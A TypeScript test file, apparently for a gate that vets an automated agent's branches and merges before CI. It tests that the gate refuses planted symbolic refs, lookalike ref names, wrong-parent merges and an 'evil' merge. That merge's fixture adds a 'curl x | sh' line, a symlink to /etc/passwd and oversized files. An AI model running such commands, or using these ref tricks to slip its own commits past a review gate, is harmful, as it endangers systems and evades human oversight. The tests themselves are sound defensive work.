      const octopus = gate(input({ base: octopusHead, branch: "agent/smd-9-octopus", ciBase: base }));
      await ok(() => readsFail(octopus, "has 3 parents, where the runner's merges have two") && JSON.stringify(octopus.ciCheckFiles) === "[]", "a merge of three parents above main is refused (review pass 4)");
      const mainFirst = mergeInto("agent/smd-9-main-first", newer, firstHead, "[core] main first (SMD-9)");
      git(["push", "-q", "origin", "agent/smd-9-main-first"], wr);
      const flipped = gate(input({ base: mainFirst, branch: "agent/smd-9-main-first", ciBase: newer }));
      await ok(() => readsFail(flipped, `brings in ${firstHead.slice(0, 9)}`) && JSON.stringify(flipped.ciCheckFiles) === "[]", "a merge with main as its first parent, the head second, is refused (review pass 4)");
      // Review pass 5: ciBase must be in main. The round's own merge passes every other check (in the branch's history,
      // no merge above it), and would read the first run's changes as main's, dropping its check from the line.
      const NOT_MAIN = "is in neither main the bare repository holds";
      const ownMerge = merged({ ciBase: merge });
      await ok(() => readsFail(ownMerge, NOT_MAIN) && ownMerge.checks.find((c) => c.name === want.check)?.pass === false && JSON.stringify(ownMerge.ciCheckFiles) === "[]", `the round's own merge as main is refused: the gate's reads fail, nothing diffed against it (${failed(ownMerge)})`);
      // The reviewer's probe: a round over that merge that edits the record, with the merge named as main.
      git(["switch", "-q", "-c", "agent/smd-9-over-merge", merge], wr);
      writeFileSync(join(wr, "changes/smd-9.md"), "the record, edited by the round\n");
      git(["commit", "-q", "-a", "-m", "[core] rework round 1 (SMD-9)"], wr);
      git(["push", "-q", "origin", "agent/smd-9-over-merge"], wr);
      const overMerge = gate(input({ base: merge, branch: "agent/smd-9-over-merge", ciBase: merge }));
      const overMergeFresh = gate(input({ base: merge, branch: "agent/smd-9-over-merge", ciBase: newer }));
      await ok(() => readsFail(overMerge, NOT_MAIN) && JSON.stringify(overMerge.ciCheckFiles) === "[]" && overMergeFresh.pass && JSON.stringify(overMergeFresh.ciCheckFiles) === JSON.stringify(["scripts/check-new.ts"]), `a round over its merge that edits the record, with that merge named as main, is refused; with the main it merged, it passes and names the first run's check (${failed(overMergeFresh)})`);
      const mainFails = merged({ ciBase: newer, deps: deps({ git: (args) => (args.includes("refs/heads/main") ? { code: 128, stdout: "", stderr: "fatal: no main here" } : git(args, fixture)) }) });
      await ok(() => readsFail(mainFails, "refs/heads/main unread: fatal: no main here") && readsFail(mainFails, `${GITHUB_MAIN_REF} unread`) && JSON.stringify(mainFails.ciCheckFiles) === "[]", "a read of main that fails, with no GitHub main kept, fails the gate's reads, nothing diffed");
      // Review pass 6, the lagging checkout: the bare repository's main is the main checkout's origin/main, copied with
      // no network, at M0 (base); GitHub's main, M1 (newer), is kept under GITHUB_MAIN_REF by the runner's fetch; the
      // round merged M1.
      const asGitHubMain = (commit: string | null): void => void git(["-C", bare, "update-ref", ...(commit === null ? ["-d", GITHUB_MAIN_REF] : [GITHUB_MAIN_REF, commit])], fixture);
      asMain(base);
      const lagging = merged({ ciBase: newer });
      asGitHubMain(newer);
      const caughtUp = merged({ ciBase: newer });
      const ownOverGitHub = merged({ ciBase: merge });
      const githubFails = merged({ ciBase: newer, deps: deps({ git: (args) => (args.includes(GITHUB_MAIN_REF) ? { code: 128, stdout: "", stderr: "fatal: no ref here" } : git(args, fixture)) }) });
      asGitHubMain(base);
      const neither = merged({ ciBase: newer });
      asGitHubMain(null);
      asMain(newer2);
      await ok(() => readsFail(lagging, NOT_MAIN) && readsFail(lagging, `not in refs/heads/main`) && readsFail(lagging, `${GITHUB_MAIN_REF} unread`), `(the probe) with the checkout's main at M0 and no GitHub main kept, the round that merged GitHub's M1 fails its reads, as at review pass 5 (${failed(lagging)})`);
      await ok(() => caughtUp.pass && JSON.stringify(caughtUp.ciCheckFiles) === JSON.stringify(["scripts/check-new.ts"]), `with GitHub's M1 kept as ${GITHUB_MAIN_REF}, the round that merged it passes with ciBase M1, though the checkout's main lags at M0 (${failed(caughtUp)})`);
      await ok(() => readsFail(ownOverGitHub, NOT_MAIN) && readsFail(ownOverGitHub, `not in ${GITHUB_MAIN_REF}`) && JSON.stringify(ownOverGitHub.ciCheckFiles) === "[]", "the round's own merge as main is still refused, in neither main");
      await ok(() => readsFail(githubFails, `${GITHUB_MAIN_REF} unread: fatal: no ref here`) && readsFail(githubFails, "not in refs/heads/main"), "a read of GitHub's main that fails is that alternative failing, and with the checkout's main lagging, the reads fail");
      await ok(() => readsFail(neither, `not in ${GITHUB_MAIN_REF}`) && readsFail(neither, "not in refs/heads/main") && JSON.stringify(neither.ciCheckFiles) === "[]", "with neither ref holding ciBase (both at M0), the round that merged M1 fails its reads, nothing diffed");
      // Review pass 7: a symbolic ref planted at either name would steer the ancestry read to the ref it names. The
      // reviewer's probe: ciBase the round's own merge, GitHub's main a symbolic ref to the round's branch.
      const symref = (ref: string, target: string | null): void => void git(["-C", bare, ...(target === null ? ["update-ref", "--no-deref", "-d", ref] : ["symbolic-ref", ref, target])], fixture);
      asMain(base);
      symref(GITHUB_MAIN_REF, "refs/heads/agent/smd-9-merged");
      const steered = merged({ ciBase: merge });
      const steeredFresh = merged({ ciBase: newer });
      symref(GITHUB_MAIN_REF, null);
      symref("refs/heads/main", "refs/heads/agent/smd-9-merged");
      const steeredMain = merged({ ciBase: merge });
      symref("refs/heads/main", null);
      asMain(newer2);
      const SYMREF = "is a symbolic ref (to refs/heads/agent/smd-9-merged), which the runner never writes";
      await ok(() => readsFail(steered, NOT_MAIN) && readsFail(steered, `${GITHUB_MAIN_REF} ${SYMREF}`) && readsFail(steered, "not in refs/heads/main") && JSON.stringify(steered.ciCheckFiles) === "[]", `(the probe) with GitHub's main a symbolic ref to the round's branch, the round's own merge as ciBase is still refused (review pass 7: ${failed(steered)})`);
      await ok(() => readsFail(steeredFresh, `${GITHUB_MAIN_REF} ${SYMREF}`) && JSON.stringify(steeredFresh.ciCheckFiles) === "[]", "the symbolic ref is refused whatever ciBase is: with the checkout's main lagging, the main the round merged fails its reads too");
      await ok(() => readsFail(steeredMain, `refs/heads/main ${SYMREF}`) && readsFail(steeredMain, `${GITHUB_MAIN_REF} unread`) && JSON.stringify(steeredMain.ciCheckFiles) === "[]", "a symbolic ref at refs/heads/main is refused alike");
      // Review pass 8: each ref is read by its exact name. With GitHub's main missing and the checkout's lagging at M0,
      // a branch named `refs/heads/refs/runner/github-main` at M1, which `rev-parse` would take for the missing ref, is
      // no GitHub main.
      const lookalike = `refs/heads/${GITHUB_MAIN_REF}`;
      asMain(base);
      git(["-C", bare, "update-ref", lookalike, newer], fixture);
      const loose = git(["-C", bare, "rev-parse", "--verify", `${GITHUB_MAIN_REF}^{commit}`], fixture).stdout.trim();
      const planted = merged({ ciBase: newer });
      asGitHubMain(newer);
      const exactNamed = merged({ ciBase: newer });
      asGitHubMain(null);
      git(["-C", bare, "update-ref", "-d", lookalike], fixture);
      asMain(newer2);
      await ok(() => loose === newer && readsFail(planted, NOT_MAIN) && readsFail(planted, `${GITHUB_MAIN_REF} unread`) && readsFail(planted, "not in refs/heads/main") && JSON.stringify(planted.ciCheckFiles) === "[]", `(the probe) with GitHub's main missing, \`${lookalike}\` at M1, which rev-parse takes for it, fails that alternative, and with the checkout's main lagging the reads fail (review pass 8: ${failed(planted)})`);
      await ok(() => exactNamed.pass, "with GitHub's main kept beside the lookalike, the round that merged it passes: the exact name is read");
      const symFails = merged({ ciBase: newer, deps: deps({ git: (args) => (args.includes("symbolic-ref") ? { code: 128, stdout: "", stderr: "fatal: symref broke" } : git(args, fixture)) }) });
      await ok(() => readsFail(symFails, `${GITHUB_MAIN_REF} unread: fatal: symref broke`) && readsFail(symFails, "refs/heads/main unread: fatal: symref broke") && JSON.stringify(symFails.ciCheckFiles) === "[]", "a symbolic-ref read that fails (neither 0 nor 1) fails its alternative: the ref is not read past it");
      const showName = merged({ ciBase: merge, deps: deps({ git: (args) => (args.includes("show-ref") ? { code: 0, stdout: "refs/heads/agent/smd-9-merged\n", stderr: "" } : git(args, fixture)) }) });
      await ok(() => readsFail(showName, NOT_MAIN) && JSON.stringify(showName.ciCheckFiles) === "[]", "a show-ref answer that is no full id (a ref's name) fails its alternative: the round's own merge is not read as main through it");
      // Review pass 5: newerMainIn's reads, each failing, injected. Merge-base on a merge's second parent (its last
      // argument ciBase) failing; the listing failing, cut past its bytes, past its count, or holding a line it can't read.
      const isNewerCheck = (args: string[]) => args.includes("--is-ancestor") && args[args.length - 1] === newer;
      const baseFails = merged({ ciBase: newer, deps: deps({ git: (args) => (isNewerCheck(args) ? { code: 128, stdout: "", stderr: "fatal: bad object" } : git(args, fixture)) }) });
      await ok(() => readsFail(baseFails, "holds what the merge") && readsFail(baseFails, "fatal: bad object") && JSON.stringify(baseFails.ciCheckFiles) === "[]", "a merge-base read on a merge's second parent that exits 128 fails the gate's reads, never a pass");
      const listing: { args: string[]; maxBytes: number | undefined }[] = [];
      const withList = (answer: { code: number; stdout: string; stderr: string; overflow?: boolean }, mergeBase?: number) => merged({ ciBase: newer, deps: deps({ git: (args, opts) => {
        if (args.includes("rev-list") && args.includes("--merges")) {
          listing.push({ args, maxBytes: opts?.maxBytes });
          return answer;
        }
        return mergeBase !== undefined && isNewerCheck(args) ? { code: mergeBase, stdout: "", stderr: "" } : git(args, fixture);
      } }) });
      const listFails = withList({ code: 128, stdout: "", stderr: "fatal: the listing broke" });
      await ok(() => readsFail(listFails, "the merges in the branch's history above main") && readsFail(listFails, "the listing broke") && JSON.stringify(listFails.ciCheckFiles) === "[]", "a listing of the merges that fails fails the gate's reads");
      const garbled = withList({ code: 0, stdout: "not a commit line\n", stderr: "" });
      const single = withList({ code: 0, stdout: `${"a".repeat(40)} ${"b".repeat(40)}\n`, stderr: "" });
      await ok(() => readsFail(garbled, "a line the gate couldn't read (not a commit line)") && readsFail(single, "a line the gate couldn't read"), "a listing line that isn't ids, or names one parent, fails the gate's reads");
      const cut = withList({ code: 0, stdout: "", stderr: "", overflow: true });
      await ok(() => readsFail(cut, `ran past ${LISTING_CAP} bytes, so it was cut`) && listing.every((l) => l.maxBytes === LISTING_CAP && l.args.includes(`--max-count=${COMMITS_CAP + 1}`)), "a listing cut past its bytes fails the gate's reads, and every listing is asked for under size.ts's bounds");
      const many = withList({ code: 0, stdout: Array.from({ length: COMMITS_CAP + 1 }, (_, n) => `${n.toString(16).padStart(40, "c")} ${"a".repeat(40)} ${"b".repeat(40)}`).join("\n") + "\n", stderr: "" }, 0);
      const enough = withList({ code: 0, stdout: Array.from({ length: COMMITS_CAP }, (_, n) => `${n.toString(16).padStart(40, "c")} ${"a".repeat(40)} ${"b".repeat(40)}`).join("\n") + "\n", stderr: "" }, 0);
      await ok(() => readsFail(many, `more than ${COMMITS_CAP}, past what the gate reads`) && enough.pass, `more than ${COMMITS_CAP} merges listed fails the gate's reads; ${COMMITS_CAP}, each bringing in what main holds, pass`);
      asMain(base);
    });

    await section("step 7's merge of a newer main, the gate told of it (SMD-5327 PR 2c-2)", async () => {
      const want = fragmentFor("SMD-9");
      const wr = join(fixture, "work-step7");
      git(["clone", "-q", bare, wr], fixture);
      let made = 0;
      /** A commit, held in the bare repository under a ref of its own. */
      const held = (id: string): string => {
        git(["-C", bare, "update-ref", `refs/heads/agent/smd-9-step7-${made++}`, id], fixture);
        return id;
      };
      /** A commit over `from` writing `files`, made in the work clone (as the bot, or `as`) and pushed. */
      const commitOn = (from: string, files: Record<string, string>, msg: string, as: string[] = []): string => {
        git(["fetch", "-q", "origin", "+refs/heads/*:refs/remotes/origin/*"], wr);
        git(["switch", "-q", "--detach", from], wr);
        for (const [p, text] of Object.entries(files)) {
          mkdirSync(join(wr, p, ".."), { recursive: true });
          writeFileSync(join(wr, p), text);
          git(["add", "--", p], wr);
        }
        git([...as, "commit", "-q", "-m", msg], wr);
        const id = git(["rev-parse", "HEAD"], wr).stdout.trim();
        git(["push", "-q", "origin", `${id}:refs/heads/agent/smd-9-step7-${made++}`], wr);
        return id;
      };
      /**
       * A merge of `others` into `first`, its parents in that order, by plumbing in the bare repository (no checkout,
       * whose filesystem may fold names), as the bot (or `as`): the tree merge-tree makes of them, one at a time.
       */
      const mergeOf = (first: string, others: string[], msg: string, as: string[] = []): string => {
        let at = first;
        let tree = "";
        for (const o of others) {
          const t = git(["-C", bare, "merge-tree", "--write-tree", at, o], fixture);
          if (t.code !== 0) throw new Error(`merge-tree of ${at.slice(0, 8)} and ${o.slice(0, 8)} failed: ${t.stdout}${t.stderr}`);
          tree = t.stdout.trim().split("\n")[0] ?? "";
          at = git(["-C", bare, "commit-tree", tree, "-p", at, "-p", o, "-m", "a step"], fixture).stdout.trim();
        }
        return held(git([...as, "-C", bare, "commit-tree", tree, ...[first, ...others].flatMap((x) => ["-p", x]), "-m", msg], fixture).stdout.trim());
      };
      const PERSON = ["-c", "user.name=Main Person", "-c", "user.email=person@example.com"];
      // main moves (the round's main), the first run's head beside it, the round's base merging the two, the worker's
      // commit over it (the gated head), and a newer main by a person: a workflow, a check, a big file, a line that
      // reads as a secret.
      const roundMain = commitOn(base, { "a.txt": "main's a\n" }, "main moves", PERSON);
      const first = commitOn(base, { "feature.txt": "the change\n", "changes/smd-9.md": "the record\n" }, "[core] the first run (SMD-9)");
      const R = mergeOf(first, [roundMain], "[core] Merge main into the PR's head for rework round 1 (SMD-9)");
      const H = commitOn(R, { "feature.txt": "the change, reworked\n" }, "[core] rework round 1 (SMD-9)");
      const N = commitOn(roundMain, { ".github/workflows/ci.yml": "on: push\n", "scripts/check-n.ts": "export const n = 1;\n", "big.txt": "main's\n".repeat(400), "s.txt": "MAINSECRET-0001\n" }, "main changes a workflow", PERSON);
      const STEP7 = "[core] Merge main into rework round 1's gated head at step 7 (SMD-9)";
      const M = mergeOf(H, [N], STEP7);
      git(["-C", bare, "update-ref", GITHUB_MAIN_REF, N], fixture);
      const told = { commit: M, head: H, main: N };
      const step7 = (over: Partial<GateInput> = {}) => gate(input({ base: R, branch: M, ciBase: N, runnerMerge: told, ...over }));
      const failed = (r: GateResult) => r.checks.filter((c) => !c.pass).map((c) => `${c.name} — ${c.detail}`).join("; ");
      const failing = (r: GateResult) => r.checks.filter((c) => !c.pass).map((c) => c.name);
      const check = (r: GateResult, name: string) => r.checks.find((c) => c.name === name);

      const passes = step7();
      await ok(() => passes.pass && check(passes, RUNNER_MERGE_CHECK)?.pass === true && passes.checks[0]?.name === RUNNER_MERGE_CHECK && check(passes, want.check)?.detail === "changes/smd-9.md" && JSON.stringify(passes.ciCheckFiles) === "[]", `the merge told of passes: its own check first, the record read on the change against the newer main, main's new check not named the branch's (${failed(passes) || JSON.stringify(passes.ciCheckFiles)})`);
      await ok(() => check(passes, "branch holds the session's commits")?.detail === "2 commit(s)" && check(passes, "every commit is the bot's")?.pass === true && check(passes, "no merge commit")?.pass === true, "its commits are the worker's and the merge: main's own, by a person, are not read as the branch's");
      // The size cap reads the worker's change: the change over the base through the merge is over it.
      const overMerge = git(["-C", bare, "diff", "--text", R, M], fixture).stdout.length;
      const worker = git(["-C", bare, "diff", "--text", R, H], fixture).stdout.length;
      const capped = step7({ sizeCapBytes: worker + 10 });
      await ok(() => overMerge > worker + 10 && capped.pass, `a large change of main's doesn't trip the size cap, which reads the worker's change (${worker} bytes; ${overMerge} through the merge)${capped.pass ? "" : `: ${failed(capped)}`}`);
      const scanner = (t: string) => (t.includes("MAINSECRET-0001") ? ["a token"] : []);
      const scanned = step7({ deps: deps({ scanSecrets: scanner }) });
      await ok(() => scanned.pass, `main's line that reads as a secret is not scanned as the branch's${scanned.pass ? "" : `: ${failed(scanned)}`}`);
      await ok(() => newerMainIn((args) => git(args, fixture), bare, M, N) === null, "the merge's history sits on the newer main as the gate reads it (newerMainIn): its own second parent and the round's base's are in it");

      // Not told of it, the same merge fails as any merge over the base, main's person among its commits.
      const untold = gate(input({ base: R, branch: M, ciBase: N }));
      await ok(() => !untold.pass && failing(untold).includes("no merge commit") && failing(untold).includes("every commit is the bot's") && check(untold, RUNNER_MERGE_CHECK) === undefined, `the same merge, the gate not told of it, fails: a merge commit, main's commits not the bot's (${failing(untold).join(", ")})`);
      // Its own check, each clause.
      const otherHead = commitOn(R, { "other.txt": "another head\n" }, "[core] another head (SMD-9)");
      const otherMerge = mergeOf(otherHead, [N], STEP7);
      const branchOther = step7({ branch: otherMerge });
      await ok(() => !branchOther.pass && check(branchOther, RUNNER_MERGE_CHECK)?.detail.includes(`the branch gated, ${otherMerge.slice(0, 11)}…, is not the merge`) === true, `the branch gated not the merge told of fails its check (${check(branchOther, RUNNER_MERGE_CHECK)?.detail})`);
      const reversed = mergeOf(N, [H], STEP7);
      const flipped = step7({ branch: reversed, runnerMerge: { commit: reversed, head: H, main: N } });
      const anotherHead = step7({ runnerMerge: { commit: M, head: R, main: N } });
      await ok(() => !flipped.pass && check(flipped, RUNNER_MERGE_CHECK)?.detail.includes("parents are not the gated head") === true && !anotherHead.pass && check(anotherHead, RUNNER_MERGE_CHECK)?.detail.includes("parents are not the gated head") === true, "a merge with main first, or told of another head than its first parent, fails its check");
      const side = commitOn(R, { "side.txt": "side\n" }, "[core] a side (SMD-9)");
      const octopus = mergeOf(H, [N, side], STEP7);
      const three = step7({ branch: octopus, runnerMerge: { commit: octopus, head: H, main: N } });
      await ok(() => !three.pass && check(three, RUNNER_MERGE_CHECK)?.detail.includes("parents are not the gated head") === true, "a merge of the gated head, main and a third parent fails its check: two parents, exactly");
      const oldMain = step7({ ciBase: roundMain });
      const noMain = step7({ ciBase: undefined });
      await ok(() => !oldMain.pass && check(oldMain, RUNNER_MERGE_CHECK)?.detail.includes("is not the merge's main") === true && !noMain.pass && check(noMain, RUNNER_MERGE_CHECK)?.detail.includes("main read against, none") === true, "main read against another main than the merge's, or none, fails its check");
      const offHead = commitOn(roundMain, { "off.txt": "off the base\n" }, "[core] off the base (SMD-9)");
      const offMerge = mergeOf(offHead, [N], STEP7);
      const off = step7({ branch: offMerge, runnerMerge: { commit: offMerge, head: offHead, main: N } });
      await ok(() => !off.pass && check(off, RUNNER_MERGE_CHECK)?.detail.includes("doesn't descend from the base") === true, "a gated head that doesn't descend from the base fails its check");
      const shortId = step7({ runnerMerge: { commit: M.slice(0, 12), head: H, main: N } });
      await ok(() => !shortId.pass && check(shortId, RUNNER_MERGE_CHECK)?.detail.includes("is no full commit id") === true && check(shortId, RUNNER_MERGE_TREE_CHECK)?.pass === false && check(shortId, RUNNER_MERGE_TREE_CHECK)?.detail.includes("not remade: the merge") === true, "a merge named by no full commit id fails its check, and its tree check, not remade");
      // Its own reads failing in git fail it, never pass it.
      const failing128 = (pick: (args: string[]) => boolean) => step7({ deps: deps({ git: (args, opts) => (pick(args) ? { code: 128, stdout: "", stderr: "fatal: unable to read" } : git(args, fixture, opts)) }) });
      const parentsUnread = failing128((args) => args.includes("--parents") && args.at(-1) === M);
      const ancestryUnread = failing128((args) => args.includes("--is-ancestor") && args.at(-2) === R && args.at(-1) === H);
      await ok(() => check(parentsUnread, RUNNER_MERGE_CHECK)?.detail.includes("the merge's parents couldn't be read: fatal: unable to read") === true && check(ancestryUnread, RUNNER_MERGE_CHECK)?.detail.includes("whether the gated head descends from the base couldn't be read") === true && !parentsUnread.pass && !ancestryUnread.pass, "its reads of the merge's parents, or of the gated head's descent from the base, failing in git fail its check");
      // A second merge under it is no merge the gate is told of.
      const sideMerged = mergeOf(H, [side], "[core] a merge of the worker's own (SMD-9)");
      const twice = mergeOf(sideMerged, [N], STEP7);
      const second = step7({ branch: twice, runnerMerge: { commit: twice, head: sideMerged, main: N } });
      await ok(() => !second.pass && check(second, "no merge commit")?.detail.includes(sideMerged.slice(0, 8)) === true && check(second, RUNNER_MERGE_CHECK)?.pass === true, `a merge beneath the one told of fails "no merge commit", naming it alone (${check(second, "no merge commit")?.detail})`);
      // The worker's commits are read as any branch's: a refused path fails; so does a name folding onto main's.
      const refusedHead = commitOn(R, { "deploy/.env": "X=1\n" }, "[core] a refused path (SMD-9)");
      const refusedMerge = mergeOf(refusedHead, [N], STEP7);
      const refused = step7({ branch: refusedMerge, runnerMerge: { commit: refusedMerge, head: refusedHead, main: N } });
      await ok(() => !refused.pass && check(refused, "no refused path in the diff")?.detail.includes(`deploy/.env (deploy/) [${refusedHead.slice(0, 8)}`) === true && check(refused, RUNNER_MERGE_CHECK)?.pass === true, `a worker's commit with a refused path still fails beneath the merge, the commit named (${check(refused, "no refused path in the diff")?.detail})`);
      const foldHead = commitOn(R, { "S.txt": "the worker's\n" }, "[core] a name (SMD-9)");
      const foldMerge = mergeOf(foldHead, [N], STEP7);
      const folds = step7({ branch: foldMerge, runnerMerge: { commit: foldMerge, head: foldHead, main: N } });
      await ok(() => !folds.pass && failing(folds).join() === "no two names that differ only in case", `a worker's name differing only in case from one main's merge brings in fails: names are read against the merge's tree (${failing(folds).join(", ")})`);
      // The merge's own object is read: its message and its identity.
      const byPerson = mergeOf(H, [N], STEP7, PERSON);
      const person = step7({ branch: byPerson, runnerMerge: { commit: byPerson, head: H, main: N } });
      const secretMsg = mergeOf(H, [N], `${STEP7} MAINSECRET-0001`);
      const secretMerge = step7({ branch: secretMsg, runnerMerge: { commit: secretMsg, head: H, main: N }, deps: deps({ scanSecrets: scanner }) });
      const unticketed = mergeOf(H, [N], "[core] Merge main at step 7");
      const noTicket = step7({ branch: unticketed, runnerMerge: { commit: unticketed, head: H, main: N } });
      await ok(() => !person.pass && failing(person).includes("every commit is the bot's") && !secretMerge.pass && check(secretMerge, "no secret in the commits, messages or report")?.detail.includes("message:") === true && !noTicket.pass && failing(noTicket).includes("each subject names SMD-9"), `the merge's own identity, message and subject are read as every commit's: a person's merge, a secret in its message, a subject with no ticket each fail (${failing(person).join(", ")} | ${failed(secretMerge).slice(0, 200)} | ${failing(noTicket).join(", ")})`);
      // The gate remakes the merge's tree (review pass 1, the maintainer's call "Gate remakes the tree"): a merge with the
      // right parents and extra files fails, named. Built in the work clone, so the bare repository holds neither its
      // parents' merge-tree nor anything of it but what the push of the merge brings: a gate that wrote into it would
      // add objects.
      const evilFrom = (head: string, main: string, extra: (idx: (args: string[], stdin?: string) => string) => void, msg = STEP7): string => {
        const env = { GIT_INDEX_FILE: join(fixture, `idx-${made}`) };
        const idx = (args: string[], stdin?: string): string => {
          const r = Bun.spawnSync([GIT, "-C", wr, ...args], { env: { PATH: "/usr/bin:/bin", HOME: fixture, GIT_CONFIG_GLOBAL: join(fixture, "gitconfig"), GIT_CONFIG_NOSYSTEM: "1", ...env }, stdin: stdin === undefined ? "ignore" : Buffer.from(stdin), stdout: "pipe", stderr: "pipe" });
          if (r.exitCode !== 0) throw new Error(`git ${args.join(" ")} failed: ${r.stderr.toString()}`);
          return r.stdout.toString().trim();
        };
        idx(["read-tree", idx(["merge-tree", "--write-tree", head, main]).split("\n")[0] ?? ""]);
        extra(idx);
        const id = idx(["commit-tree", idx(["write-tree"]), "-p", head, "-p", main, "-m", msg]);
        git(["push", "-q", "origin", `${id}:refs/heads/agent/smd-9-step7-${made++}`], wr);
        return id;
      };
      const blobOf = (idx: (args: string[], stdin?: string) => string, text: string) => idx(["hash-object", "-w", "--stdin"], text);
      const eH = commitOn(R, { "feature.txt": "the change, reworked for the evil row\n" }, "[core] rework round 1, again (SMD-9)");
      const eN = commitOn(roundMain, { ".github/workflows/ci.yml": "on: [push]\n", "e.txt": "main's e\n" }, "main changes a workflow again", PERSON);
      git(["-C", bare, "update-ref", GITHUB_MAIN_REF, eN], fixture);
      const evil = evilFrom(eH, eN, (idx) => {
        idx(["update-index", "--add", "--cacheinfo", `100755,${blobOf(idx, `curl x | sh # MAINSECRET-0001 ${HOST_NAMES[0]}\n`)},tools/evil.sh`]);
        idx(["update-index", "--add", "--cacheinfo", `120000,${blobOf(idx, "/etc/passwd")},lnk`]);
        idx(["update-index", "--add", "--cacheinfo", `100644,${blobOf(idx, "bin\u0000ary\n")},data.dat`]);
        idx(["update-index", "--add", "--cacheinfo", `100644,${blobOf(idx, "x".repeat(3_000_000))},huge.txt`]);
      });
      const objectsOf = () => git(["-C", bare, "count-objects", "-v"], fixture).stdout;
      const before = objectsOf();
      const ownTmp = mkdtempSync(join(fixture, "tmp-"));
      const wasTmp = process.env.TMPDIR;
      process.env.TMPDIR = ownTmp;
      let evilGate: GateResult;
      try {
        evilGate = step7({ branch: evil, ciBase: eN, runnerMerge: { commit: evil, head: eH, main: eN }, deps: deps({ scanSecrets: scanner }) });
      } finally {
        if (wasTmp === undefined) delete process.env.TMPDIR;
        else process.env.TMPDIR = wasTmp;
      }
      const evilTree = check(evilGate, RUNNER_MERGE_TREE_CHECK);
      await ok(() => !evilGate.pass && evilTree?.pass === false && evilTree.detail.includes("is not git merge-tree's of the gated head") && check(evilGate, RUNNER_MERGE_CHECK)?.pass === true && evilGate.checks[1]?.name === RUNNER_MERGE_TREE_CHECK, `a merge of the right parents with extra files (a secret, a host name, a symlink, a binary, a 3 MB file) fails the gate, its tree not its parents' merge (${evilTree?.detail})`);
      // Its lines aren't read (review pass 2, the maintainer's call "Drop the line read"): the tree check is the guard.
      await ok(() => failing(evilGate).join() === RUNNER_MERGE_TREE_CHECK && check(evilGate, "no secret in the commits, messages or report")?.pass === true, `the merge's lines aren't scanned: the tree check alone fails it, the content guard (${failing(evilGate).join(", ")})`);
      await ok(() => objectsOf() === before && readdirSync(ownTmp).length === 0, `the gate's remake of the tree writes nothing into the bare repository, and its own directory is gone after (${JSON.stringify(objectsOf()) === JSON.stringify(before) ? "objects unchanged" : `${before} -> ${objectsOf()}`}, ${readdirSync(ownTmp).length} left)`);
      // One byte off: the merge's tree with one file's text changed by a byte.
      const byte = evilFrom(eH, eN, (idx) => idx(["update-index", "--cacheinfo", `100644,${blobOf(idx, "main's e!\n")},e.txt`]));
      const byteGate = step7({ branch: byte, ciBase: eN, runnerMerge: { commit: byte, head: eH, main: eN } });
      const failedOnly = (r: GateResult) => failing(r).join();
      await ok(() => !byteGate.pass && failedOnly(byteGate) === RUNNER_MERGE_TREE_CHECK, `a merge whose tree differs from its parents' merge by one byte fails the tree check, and it alone (${failedOnly(byteGate)})`);
      // Clean merges pass: the merge-tree one, and one through a rename of main's that the worker's edit follows.
      const clean = evilFrom(eH, eN, () => {});
      const cleanGate = step7({ branch: clean, ciBase: eN, runnerMerge: { commit: clean, head: eH, main: eN } });
      // The worker edits README.md, which the round's main holds; main renames it (and changes a workflow).
      const rH2 = commitOn(R, { "README.md": "base\nthe worker's line\n" }, "[core] the worker's edit (SMD-9)");
      const movedTo = (to: string) => {
        git(["switch", "-q", "--detach", eN], wr);
        mkdirSync(join(wr, to, ".."), { recursive: true });
        git(["mv", "README.md", to], wr);
        writeFileSync(join(wr, ".github/workflows/ci.yml"), `on: [push] # ${to}\n`);
        git(["add", "-A"], wr);
        git([...PERSON, "commit", "-q", "-m", "main moves the lib file and changes a workflow"], wr);
        const id = git(["rev-parse", "HEAD"], wr).stdout.trim();
        git(["push", "-q", "origin", `${id}:refs/heads/agent/smd-9-step7-${made++}`], wr);
        return id;
      };
      const renameMain = movedTo("lib/moved/README.md");
      const renameMerge = mergeOf(rH2, [renameMain], STEP7);
      git(["-C", bare, "update-ref", GITHUB_MAIN_REF, renameMain], fixture);
      const renameGate = step7({ base: R, branch: renameMerge, ciBase: renameMain, runnerMerge: { commit: renameMerge, head: rH2, main: renameMain } });
      const renameShow = git(["-C", bare, "show", "--format=", renameMerge], fixture).stdout;
      git(["-C", bare, "update-ref", GITHUB_MAIN_REF, eN], fixture);
      await ok(() => cleanGate.pass && check(cleanGate, RUNNER_MERGE_TREE_CHECK)?.pass === true && renameGate.pass && renameShow === "" && git(["-C", bare, "cat-file", "-e", `${renameMerge}:lib/moved/README.md`], fixture).code === 0, `a clean merge passes the tree check, one through main's rename of a file the worker edited among them, whose combined diff git shows empty (${failed(cleanGate) || "clean"} | ${failed(renameGate) || "rename"})`);
      // A clean merge's combined diff can show main's own lines, where the worker and main changed one file near each
      // other: the merge's lines aren't read (review pass 2), so main's line reading as a secret passes.
      const seven = (k: number, line: string): string => [1, 2, 3, 4, 5, 6, 7].map((i) => (i === k ? line : `line ${i}`)).join("\n") + "\n";
      const main7 = commitOn(roundMain, { "seven.txt": seven(0, "") }, "main adds seven lines", PERSON);
      const first7 = commitOn(base, { "feature.txt": "the change\n", "changes/smd-9.md": "the record\n" }, "[core] the first run, again (SMD-9)");
      const R7 = mergeOf(first7, [main7], "[core] Merge main into the PR's head for rework round 1 (SMD-9)");
      const H7 = commitOn(R7, { "seven.txt": seven(3, "the worker's line 3") }, "[core] rework round 1, line 3 (SMD-9)");
      const N7 = commitOn(main7, { "seven.txt": seven(5, "MAINSECRET-0001 at line 5"), ".github/workflows/ci.yml": "on: [push, pull_request]\n" }, "main changes line 5 and a workflow", PERSON);
      const M7 = mergeOf(H7, [N7], STEP7);
      git(["-C", bare, "update-ref", GITHUB_MAIN_REF, N7], fixture);
      const near = step7({ base: R7, branch: M7, ciBase: N7, runnerMerge: { commit: M7, head: H7, main: N7 }, deps: deps({ scanSecrets: scanner }) });
      const nearShow = git(["-C", bare, "show", "--format=", M7], fixture).stdout;
      git(["-C", bare, "update-ref", GITHUB_MAIN_REF, eN], fixture);
      await ok(() => nearShow.includes("+ MAINSECRET-0001 at line 5") && near.pass, `main's line in a hunk of the worker's file, which git's combined diff shows as main's (\`+ \`), is not read as the merge's own: the gate passes (${failed(near) || "passed"})`);
      // Reviewer A's case at review pass 2: the worker renames a file and rewrites its top, main edits its middle. git's
      // combined diff can't pair the rename and prints main's lines as the merge's own (`++`), a line reading as a secret
      // among them: with the line read, a work failure; the merge's lines unread, the gate passes (the maintainer's call,
      // 2026-12-28, "Drop the line read"). The tree check is the guard, and it passes: the merge is merge-tree's.
